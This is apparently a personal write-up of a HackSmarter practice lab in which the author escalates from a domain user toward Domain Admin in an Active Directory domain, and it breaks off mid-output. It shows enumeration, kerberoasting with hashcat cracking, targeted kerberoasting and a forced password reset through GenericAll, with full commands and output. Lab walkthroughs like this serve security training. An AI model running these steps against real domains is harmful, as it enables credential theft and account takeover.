---
created: 2026-12-03
tags:
  - note
  - journal
  - cyberStuff
  - cyber
  - AD
title: HackSmarter - Arasaka
date: 2026-12-03T07:55:56.835Z
lastmod: 2026-12-03T10:29:09.484Z
---
link : https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take

decs

```
# Scenario

Starting Credentials


faraday:hacksmarter123


You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, `faraday`.

The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.
```

we start with a simple rustscan

```bash
┌──(k㉿kali)-[~/Downloads]
└─ rustscan -a $IP -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Port scanning: Making networking exciting since... whenever.

[~] The config file is expected to be at "/home/k/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.141.54:53
Open 10.1.141.54:88
Open 10.1.141.54:135
Open 10.1.141.54:139
Open 10.1.141.54:389
Open 10.1.141.54:445
```

while we let the scan to enumerate, lets see if we have some shares on the creds we are provided with

```bash
┌──(k㉿kali)-[~]
└─ nxc smb $IP -u 'faraday' -p 'hacksmarter123' --shares
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\faraday:hacksmarter123
SMB         10.1.141.54     445    DC01             [*] Enumerated shares
SMB         10.1.141.54     445    DC01             Share           Permissions     Remark
SMB         10.1.141.54     445    DC01             -----           -----------     ------
SMB         10.1.141.54     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.141.54     445    DC01             C$                              Default share
SMB         10.1.141.54     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.141.54     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.141.54     445    DC01             SYSVOL          READ            Logon server share
```

and we have some , cool\
now lets create a host file using nxc

```bash
┌──(k㉿kali)-[~]
└─ nxc smb $IP -u 'faraday' -p 'hacksmarter123' --generate-hosts-file hosts.txt
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\faraday:hacksmarter123

┌──(k㉿kali)-[~]
└─ cat hosts.txt
10.1.141.54     DC01.hacksmarter.local hacksmarter.local DC01

┌──(k㉿kali)-[~]
└─
```

cooln, now copy paste the content of hosts.txt into your /etc/hosts file

now we can run bloodhound

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc ldap $IP -u 'faraday' -p 'hacksmarter123' --bloodhound --collection All --dns-server $IP
LDAP        10.1.141.54     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)
LDAP        10.1.141.54     389    DC01             [+] hacksmarter.local\faraday:hacksmarter123
LDAP        10.1.141.54     389    DC01             Resolved collection methods: dcom, acl, localadmin, group, container, objectprops, psremote, rdp, trusts, session
LDAP        10.1.141.54     389    DC01             Done in 0M 31S
LDAP        10.1.141.54     389    DC01             Compressing output into /home/k/.nxc/logs/DC01_10.1.141.54_2026-12-03_102139_bloodhound.zip
```

enumerating users on the share :

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --users

SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\faraday:hacksmarter123
SMB         10.1.141.54     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.1.141.54     445    DC01             Administrator                 2025-09-18 22:40:20 0       Built-in account for administering the computer/domain
SMB         10.1.141.54     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.1.141.54     445    DC01             krbtgt                        2025-09-21 02:51:44 0       Key Distribution Center Service Account
SMB         10.1.141.54     445    DC01             Goro                          2025-09-21 15:00:31 0       Loyal to a fault
SMB         10.1.141.54     445    DC01             alt.svc                       2025-09-21 15:07:42 0       Trapped for eternity
SMB         10.1.141.54     445    DC01             Yorinobu                      2025-09-21 15:12:44 0
SMB         10.1.141.54     445    DC01             Hanako                        2025-09-21 14:59:03 0       Waiting at embers
SMB         10.1.141.54     445    DC01             Faraday                       2025-09-21 15:06:45 0
SMB         10.1.141.54     445    DC01             Smasher                       2025-09-21 15:01:20 0
SMB         10.1.141.54     445    DC01             Soulkiller.svc                2025-09-21 15:30:13 0       Certificate managment for soulkiller AI
SMB         10.1.141.54     445    DC01             Hellman                       2025-09-21 15:04:19 0
SMB         10.1.141.54     445    DC01             kei.svc                       2025-09-21 15:05:16 0       Trapped for eternity
SMB         10.1.141.54     445    DC01             Silverhand.svc                2025-09-21 15:03:10 0       Trapped for eternity
SMB         10.1.141.54     445    DC01             Oda                           2025-09-21 15:02:14 0
SMB         10.1.141.54     445    DC01             the_emperor                   2025-11-06 17:19:03 0
SMB         10.1.141.54     445    DC01             [*] Enumerated 15 local users: HACKSMARTER
```

15 users , the Soulkiller.svc carries a description referencing certificate management.\
lets try to kerberoast this\
run `nxc ldap $IP -u 'faraday' -p 'hacksmarter123' --kerberoasting output.txt`\
this will return us

```bash
LDAP        10.1.141.54     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)
LDAP        10.1.141.54     389    DC01             [+] hacksmarter.local\faraday:hacksmarter123
LDAP        10.1.141.54     389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.141.54     389    DC01             [*] Total of records returned 1
LDAP        10.1.141.54     389    DC01             [*] sAMAccountName: alt.svc, memberOf: [], pwdLastSet: 2025-09-21 18:07:42.894050, lastLogon: <never>
LDAP        10.1.141.54     389    DC01             $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\alt.svc*$80a9cf6aa6997f6f54146695d9eafa6f$4dffc4b06be8d66b6d8ebae03f78b13477fefc121208e6047ea7b66cbc7a9585f8ca863dcd58838f02dfb9fe27043931eadf6e23e341dfd84566086e3bbe06644828834578a5bb55ca1ea22c32e538a355daaf8e1f3ea2129d6d1d683facc14c116cd7368101169b160e3c04aa552efa0c02d00ffd7751413dbaf690df93a0327246f3f46677f5f7b2cdc77ef29e817b30a5c038bec49e5892bd08977df1bdab61ff37fece4b9e334dcda4ff21cff945d830da75211225d6269caefaa61f6d0b72033f84397b7db8ec71d6620d3e3f5e469e1459e9ec2c8e273502528d76da678883b6076ec2d2f8c43ea32d430ad0dd9e7afc57df9897c252a43e28992faba7751f576b1bf56f2bf9be6e960cdac739805aebfd5481de0d0e71cc08671e223826a246ededa08d74e032202e898edcc37c031decd4809186ea7064d7e0be89df544789e9acad0510407b9a0f0f4b4eed3632b64ef491eed00d703ceee8be891082428c22cadfa6c332cc188e78ba95a271ae1a4409e2aef355ab6e8585b2137e0eeabb90d7badab52005e42ab825fb9b68bb15148c452a5e0ac434d9cb1a99bf39e5877591d84790e9f3c46c9351d5f603933286cd90f3a62f318f9c069cef3322c02e20a62ba1328a1135a9f5fd37957661d61115a8ef00486ee9fce1f815f16a1a04d3b4469abd8b3d184c3e3f89b4760f61b0b69168946877473cdd36c63ca0269c47e4ed1102207ccbddef23940feb25fdde91f63c0166ef97126d8db7732d41feeb9d2f02cf9a561479ec692a44e7f565d5a80dcba42804bab8b03325bc292642631b2f8dd4897769a2e5c25c7bc5b34c91161d2a900c67159c4cac7f81419e837ada3565bf235b937cb290082115964f931b9253eec5e109ceb6984b211bb11d6f959cb68b76b826f2e8c361b1921f8f315d35fb828a4ad6d247dc5c3893096cfcbabe2d0e90b9fac153913283fd397e5bb0f026533d21176aa82fc5c141adc7d01319019267211bc63956873bd937572a19c440ce09ef730611936b6ad20ea442606c2e58661ce56efea58dd296f89222bc435f8de4aef25da9676f04d0a9eb06c034ae5c1a7fb7b9e333ecc5ef764c44441e86caaa090a1cd8269405042610ca00402a4b85741795bb277a59fc354a146d8856d2b33ad315feafe9ffe337076c9b1a31a8173ec9c4db0074507a3f08d5166d71080a1d4ae0ec1aef9d842a2e8ea03ff4f5690956a0b31a2d64fd36a04e111baa98017a85c5d45b0d9d8be1b8a60690258e5dfaca8ff541c3779e93e9f9d7c286aee134de8c5eb1c7c55b07e11e83d648de00f84109b2a6bdc26c096bb93dfa9120a07849c87dfe654d9a9029183b4895ba64b31d0bf3c02d32cc99075dc847ac9c14aec6ec3ff697001c70a8614425335d9c641578fa36f4214fc48ec83de9efb4324ba4072277b5af542131a772972a614bdc17ced167d806f1c347dde21c0ccae2793e50fccab02a63701b71c933eff9ae3208e9c035b79a27aea834783e3afb23
```

cool a long hash , lets to crack it with john

```bash
hashcat output.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

cuInit(): no CUDA-capable device is detected

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12450H, 6823/13647 MB (2048 MB allocatable), 12MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 515 MB (9214 MB free)

Dictionary cache built:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507
* Keyspace..: 14344385
* Runtime...: 0 secs

$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\alt.svc*$80a9cf6aa6997f6f54146695d9eafa6f$4dffc4b06be8d66b6d8ebae03f78b13477fefc121208e6047ea7b66cbc7a9585f8ca863dcd58838f02dfb9fe27043931eadf6e23e341dfd84566086e3bbe06644828834578a5bb55ca1ea22c32e538a355daaf8e1f3ea2129d6d1d683facc14c116cd7368101169b160e3c04aa552efa0c02d00ffd7751413dbaf690df93a0327246f3f46677f5f7b2cdc77ef29e817b30a5c038bec49e5892bd08977df1bdab61ff37fece4b9e334dcda4ff21cff945d830da75211225d6269caefaa61f6d0b72033f84397b7db8ec71d6620d3e3f5e469e1459e9ec2c8e273502528d76da678883b6076ec2d2f8c43ea32d430ad0dd9e7afc57df9897c252a43e28992faba7751f576b1bf56f2bf9be6e960cdac739805aebfd5481de0d0e71cc08671e223826a246ededa08d74e032202e898edcc37c031decd4809186ea7064d7e0be89df544789e9acad0510407b9a0f0f4b4eed3632b64ef491eed00d703ceee8be891082428c22cadfa6c332cc188e78ba95a271ae1a4409e2aef355ab6e8585b2137e0eeabb90d7badab52005e42ab825fb9b68bb15148c452a5e0ac434d9cb1a99bf39e5877591d84790e9f3c46c9351d5f603933286cd90f3a62f318f9c069cef3322c02e20a62ba1328a1135a9f5fd37957661d61115a8ef00486ee9fce1f815f16a1a04d3b4469abd8b3d184c3e3f89b4760f61b0b69168946877473cdd36c63ca0269c47e4ed1102207ccbddef23940feb25fdde91f63c0166ef97126d8db7732d41feeb9d2f02cf9a561479ec692a44e7f565d5a80dcba42804bab8b03325bc292642631b2f8dd4897769a2e5c25c7bc5b34c91161d2a900c67159c4cac7f81419e837ada3565bf235b937cb290082115964f931b9253eec5e109ceb6984b211bb11d6f959cb68b76b826f2e8c361b1921f8f315d35fb828a4ad6d247dc5c3893096cfcbabe2d0e90b9fac153913283fd397e5bb0f026533d21176aa82fc5c141adc7d01319019267211bc63956873bd937572a19c440ce09ef730611936b6ad20ea442606c2e58661ce56efea58dd296f89222bc435f8de4aef25da9676f04d0a9eb06c034ae5c1a7fb7b9e333ecc5ef764c44441e86caaa090a1cd8269405042610ca00402a4b85741795bb277a59fc354a146d8856d2b33ad315feafe9ffe337076c9b1a31a8173ec9c4db0074507a3f08d5166d71080a1d4ae0ec1aef9d842a2e8ea03ff4f5690956a0b31a2d64fd36a04e111baa98017a85c5d45b0d9d8be1b8a60690258e5dfaca8ff541c3779e93e9f9d7c286aee134de8c5eb1c7c55b07e11e83d648de00f84109b2a6bdc26c096bb93dfa9120a07849c87dfe654d9a9029183b4895ba64b31d0bf3c02d32cc99075dc847ac9c14aec6ec3ff697001c70a8614425335d9c641578fa36f4214fc48ec83de9efb4324ba4072277b5af542131a772972a614bdc17ced167d806f1c347dde21c0ccae2793e50fccab02a63701b71c933eff9ae3208e9c035b79a27aea834783e3afb23:babygirl1

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter....3afb23
Time.Started.....: Thu Dec  3 10:28:20 2026 (0 secs)
Time.Estimated...: Thu Dec  3 10:28:20 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  3562.1 kH/s (2.07ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 12288/14344385 (0.09%)
Rejected.........: 0/12288 (0.00%)
Restore.Point....: 0/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 123456 -> hawkeye
Hardware.Mon.#01.: Temp: 61c Util: 10%

Started: Thu Dec  3 10:28:08 2026
Stopped: Thu Dec  3 10:28:21 2026

```

and we got `alt.svc:babygirl1`\
now lets verified it against smb :

```bash
┌──(k㉿kali)-[~/Downloads]
└─ netexec smb $IP -u 'alt.svc' -p 'babygirl1' --shares
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\alt.svc:babygirl1
SMB         10.1.141.54     445    DC01             [*] Enumerated shares
SMB         10.1.141.54     445    DC01             Share           Permissions     Remark
SMB         10.1.141.54     445    DC01             -----           -----------     ------
SMB         10.1.141.54     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.141.54     445    DC01             C$                              Default share
SMB         10.1.141.54     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.141.54     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.141.54     445    DC01             SYSVOL          READ            Logon server share
```

and the credentials are confirmed , but we have the same share access as before.\
now we have to investigate the alt.svc using:

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc ldap $IP -u 'alt.svc' -p 'babygirl1' --bloodhound --collection All --dns-server $IP
LDAP        10.1.141.54     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)
LDAP        10.1.141.54     389    DC01             [+] hacksmarter.local\alt.svc:babygirl1
LDAP        10.1.141.54     389    DC01             Resolved collection methods: localadmin, dcom, container, trusts, psremote, rdp, session, acl, group, objectprops
LDAP        10.1.141.54     389    DC01             Done in 0M 28S
LDAP        10.1.141.54     389    DC01             Compressing output into /home/k/.nxc/logs/DC01_10.1.141.54_2026-12-03_103448_bloodhound.zip
```

this will give us a .zip file which if we setup bloodhound , it will generate the following:

> for an in-depth blo0dhound tutorial what [this](https://www.youtube.com/watch?v=whTdMlJGViM)\
> ![](/images/blog-ul-meu/static/Pasted%20image%2020261203104127.png)

GenericAll opens more than path , we can try Kerberoasting with the following script :\
https://github.com/ShutdownRepo/targetedKerberoast , it sets the SPN, requests the TGS, and removes the SPN after.

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ python3 targetedKerberoast.py -v -d 'hacksmarter.local' -u 'alt.svc' -p 'babygirl1'
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (alt.svc)
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$346395a2e0f159576a50a0839e4b4b27$0eb81c17b89e193f4b6f1a364ad2e98a86bf73c91e628a096d0b8e2b58f4c6c526476213ed2899664f4028c59650f27144dd8af3f4cfd0a4dc5c14647d116a109812b2afca125c5efe0bd55d682cb18f59c47f8bd08f8d9385b072cbf2a9cf5d97a03342c9333bf3821407d57ede18e7694072860026f0d5d72f6dc860d7d9141aec0f3d6d1baf87afde60382d7777ddde7d66193283b2065abc0b4e608693edccb13e417b6111c177c751bc7f16a99365f51f9ab9ebb14f54fde39c52350c98bd339c528a1c5de824747ef3e3938c9ec4cb61511f70ff07b0de3c7305da7b8f56d9d63330ce2f44bcc71200c03bb10332988620c21d0f801cec574296ee917e3f40c06e6d293dcafc410775384b5fce3ec0b6c3de2c3de3b6f9d1d10b87f67d42b4c324bd764b8f508c1705169bc2686bddb9d4b5a1171a480703be437166aa17c427ba9163751f3a271b04a237916fd75fd579ede95bed48bb43e5e5087da92917f96f7cc193124e57276a7de7fa1e484ed9aeeede8755ccaa053d546f8b7c9242164e3f012f98362e0b548dce40d53a5c106d33f43d3ce03447372331fecc91b30c328b3bf848d6ec83dca9d71c094e6fbbe6cd22a97e9a27b259c47facd242af7b2d2f3caf653f56f421597aad9e6af706cc1b7432aa58faa71f8d089563eebedd7941d64d9655db4a993a606bd5a8294f0622b66f10f4bba947be757c8b35053740f152076db60846f267d461962a47de1b7c4a854f821563b59568013fcde781716dcd3141c1a9c838818f2b07cd0ee6bbc0042356dd25938c7355c4c47d23b3e02b2499ddde7f1e0a45f714b7b3deb64bf20e28800ccafc13a227024c9600a5018289aec9a10a2992654e6a33f4f1f81341282c67ca2fef51e5dfaf38dc1d1a6896272f99f14c96a060a9ee4a4ff528249d1f013bb16ed8841e517e853968954658d151916c2dd3a5ef656e98239c852d7bb0aa9328d94adeff1770fe25a7e46f2d377f565ebea56dd502365b6c300e55f1f0db16827a31e133ec46b6b028ec7990df82be47556fadf9fe7cc80883de04247f9f312a74eba276dfef771212b320f96258f5b59087d945cc74ec973f36c909e584ff00bd87688b1b5e1f635237de77437731492b1914a9522bdc5cfbb2594f23a37d654fc1660972fbacf2fa9541417097e8a08f949f6f8bdd479d826cdaea813b6c4894781c42804a94a4135f538352e487f9920aa32ad8796878f9516bb938d6bd8cd7cbd4555486b83da7da8b61146dfd82441a4dfc90d2dfd8722eac3c3ef93c01a47811515e7fe82216878d859eb60276a86a550ff8592c9f04b09c5ba4e8116165313ecba00deed155272c6b21be4d4e27e6bca44f6ad6ce4544d29c2a80313715647a1f3c509c2d5a8308e974ee2dbb9a439afce581167b48802fc83b945f09a82ceaffbd250e7472c60e64a47dd679f03d0f7baeff724046124146ed9c2eef4a0edb1f3caa97d1efa56d0f1acf50253c34f506099e223198f04ce62b869e4f74e7a426a96f31a676897b558d5a3480
[VERBOSE] SPN added successfully for (Yorinobu)
[+] Printing hash for (Yorinobu)
$krb5tgs$23$*Yorinobu$HACKSMARTER.LOCAL$hacksmarter.local/Yorinobu*$e8608299cfc5ac1cde313d416967d433$5d824ac9fefe488f839fd51dcb462b772880b32df42c4f325fff3036ff7fd645032c62162380df6b5941935de28642e620fce9b30b103f03aab250bc0d08a65faca2ff608b8a841b4b31ab455dca1157fa526b18916cd7315685c9ea42b73fe958b198a95baf83f6565bb3d99cf762923543a71e640d841bf629dbe7e6768a8d737f69d56f917044a90d6564b7e6550be18f34bd9b95064ccb46cc392e0ebdcce781b3f093b2be552e0a4be1c884a3726da26272e843fbc7c79911e0f26627beeb5fceb4592316399bbce80a75024bc06a49ac5063162651873b32a0b8343ee48b7d8728a392edf50cbc94d38cd1601cae3adf76adac558029949868c1b0581950f441224b6a0901ed90be3586210fd48fcb2c076f11f85234492264daaccd1e4cb851c0f43128639a053ed53b7c6f696d67a7e88f7d1d283812222f3d0ed59729328e2aaa7bb906d1df506fe4b41d0b08a0d643894ccfcd9e4b02b4606b525f3711acfb70e071c25ff2294207f6d981881b59b79399f12936fdd854f1b5540693c5ea512dd8966b80d9fe0db3c70ab2747c8c833ed14cc956f4abdb2a4833fc40c88aa507d6256fc8f6c11e687a217e3fa645c949260f1512890adbbb908b4a08b09329ecafe98fb766b3b7e8f1511bea0720c7e08e1a33c1d952f70ccd838353906657394dcd88c947147761e699de84c28fddc01b186f70d3ec68ee790a0740194f9c4afe819e15a5aee69c897f83c97dc8212991ae2b653e4167fcc72745a18da8320331ccdcfc0278a319345ad1679014151370581cb7559c393c0a85afbfe1afab38cd5b4479ec124a4359f4f22df641e3d7aee560e87211c13ca1c2c767812a8ac1444ec12b7bb11b01cf5169f0b89dd2d6f8d5b0b45af0d81b15538dade181e7d8f4a9d6b87d1e25ca1bcb9eeacccbb87df764552f3533f167bab7ccb74d1cc0d80af22a085548f6bf8fc5414799fcfda3e9dffae0e07d60793a90b6454ca986fb01b0a1e88c64a7448eaa3d30dd56f22cf26730b86bfe4a831796881f2d29021abb1654983e2ad44a72efdd32fdf01e189baf63c2d5f8f0481ad25a3c3636c3414f40c36c758dcefc53036e8db71124318bef7626365892209bd7c2d1dd9f3d4439ea36aeaf477fb685e9a217f992c4b4d308a7c5e157179fbe38daf24b634304029ef16f17e58952f1587a0d7cbb2c030f14358c11ca62bad2d025e41aa79468d0bb5ffdef4d5c8a718486d522a2733047073ac721b6c133af52e29738ca66688a246353b7d625344506499837327a22daf1c722327936092e0bd064e614a13d80be65b5bdb068db101c1e37ae855023c23af9aa634e3fda224dd5a3cdc11c2d04a62e8b189067bf9cd31dd73abe43b118b0e2e0d85e84c7f179d6cc7dbbc5bb287ccd70700187e553ac4f75267cc6fa5eee43aaadabb3c88f23845561bae855135a3ea1b3af9f2f3aea93d49bdd0caceb6d631f14c8176d4eb5bbb2eefe14e10436af470de3653a31d1e5032b0c98ad36fbcd0537c7a3b507bf9d209317c4b907e0b849
[VERBOSE] SPN removed successfully for (Yorinobu)
```

we get a hash for yorinobu , lets crack it using john

```bash

┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ hashcat yorinobu_hash.txt /usr/share/wordlists/rockyou.txt

hashcat (v7.1.2) starting in autodetect mode

cuInit(): no CUDA-capable device is detected

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12450H, 6823/13647 MB (2048 MB allocatable), 12MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 515 MB (8985 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

Approaching final keyspace - workload adjusted.

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*Yorinobu$HACKSMARTER.LOCAL$hacksmarter...e0b849
Time.Started.....: Thu Dec  3 11:53:02 2026 (3 secs)
Time.Estimated...: Thu Dec  3 11:53:05 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  4996.5 kH/s (1.65ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)
Progress.........: 14344385/14344385 (100.00%)
Rejected.........: 0/14344385 (0.00%)
Restore.Point....: 14344385/14344385 (100.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: !carolyn -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 75c Util: 71%

Started: Thu Dec  3 11:53:01 2026
Stopped: Thu Dec  3 11:53:06 2026
```

it seems that yorinobu passowrd is not on rockyou.txt , so we can try another path.\
We can use genericAll to password reset even if we dont know the current one.

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ net rpc password "yorinobu" "someCoolAhhPassword" -U "hacksmarter.local"/"alt.svc"%"babygirl1" -S $IP
```

the command should return no output , which means it succeeded.\
now we can log in with the new pass.\
and we can display some shares :

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ netexec smb hacksmarter.local -u 'yorinobu' -p 'someCoolAhhPassword' --shares
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\yorinobu:someCoolAhhPassword
SMB         10.1.141.54     445    DC01             [*] Enumerated shares
SMB         10.1.141.54     445    DC01             Share           Permissions     Remark
SMB         10.1.141.54     445    DC01             -----           -----------     ------
SMB         10.1.141.54     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.141.54     445    DC01             C$                              Default share
SMB         10.1.141.54     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.141.54     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.141.54     445    DC01             SYSVOL          READ            Logon server share
```

which means the new creds are valid .\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203115903.png)\
yorinobu outbound object control displays `GenericWrite` over `Soulkiller.svc`

we will use genericwrite now , it does not allow a password reset the way GenricAll allows, but we can write attributes including an SPN, which is that a Targeted Kerberoast needs.

and we receive this :

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ python3 targetedKerberoast.py -v -d 'hacksmarter.local' -u 'yorinobu' -p 'someCoolAhhPassword'
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (alt.svc)
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$6cfb917fb47268fb57d1e879f72630bd$4895765153538090b125c7783d761a2fa889f7f2bbaf8a10f7c11bcd9516280cd84c40970067e74e205cb9ab6b1d206b2632718cd78efcc49130c407e6adbd77d4b79040f6cc7725134063692d677f3070c3bfebc186eead50c585ba6d8557863fbea1877dd177ad3d8bfe965e7a7dfacf9916dbc3acb05d8de35563307fc0658b9456f0a26c6abd741b5645ceb1e7e9ed0f3b197219b8af9aa9e80536e922423f92af3d642dd1810fde1ad1eb89e25a3ac04ca2b131d19b6571064eab293f3eed3b39ae401889903f1ac30a890a196e6c0405ccfc8acf3327e9156444ff7d62b923c35208f1cc086b5ac123aae48aaa7b73ead02713cef20b68269618763c126e23ebed83c8c3f0b2fb1fd65ce4912041317a5e57225816e393dbd6898bc7f1dde53430deb349a6d95d1c46f54486bf7b2700319cb7ea98827e83ebbdb17cd5aa2d8d74ea18eedc3154cd6653271240e48f41dc12a1e616e7daeafac4e8438340775fc30cca3eeb29cad559b1027d61ae868babf35c096d3d9fd425246c3d061fbaf585dab89e15153af732b518a69eb5a2baec877eb238caea55054b193139b4ea34d48a2710d791cfc5943b7f2140b2a7eb03ffb6b9ce63cb469ae9d8faff92776337427698eb37c7fa4cee17d626e0725bc10086bbf98370878b24284383898f72b8dfcfc56f514c48e02f78254bfd31aad2a050585c2825abc0d593b8488fe0ffec1530182e548533c0d0115c84fff875b68d3e62c95e71109ff8fc4933dabaf4817e65ccc9148478715f198b6fc2b9089b9ece1af7e15bbcd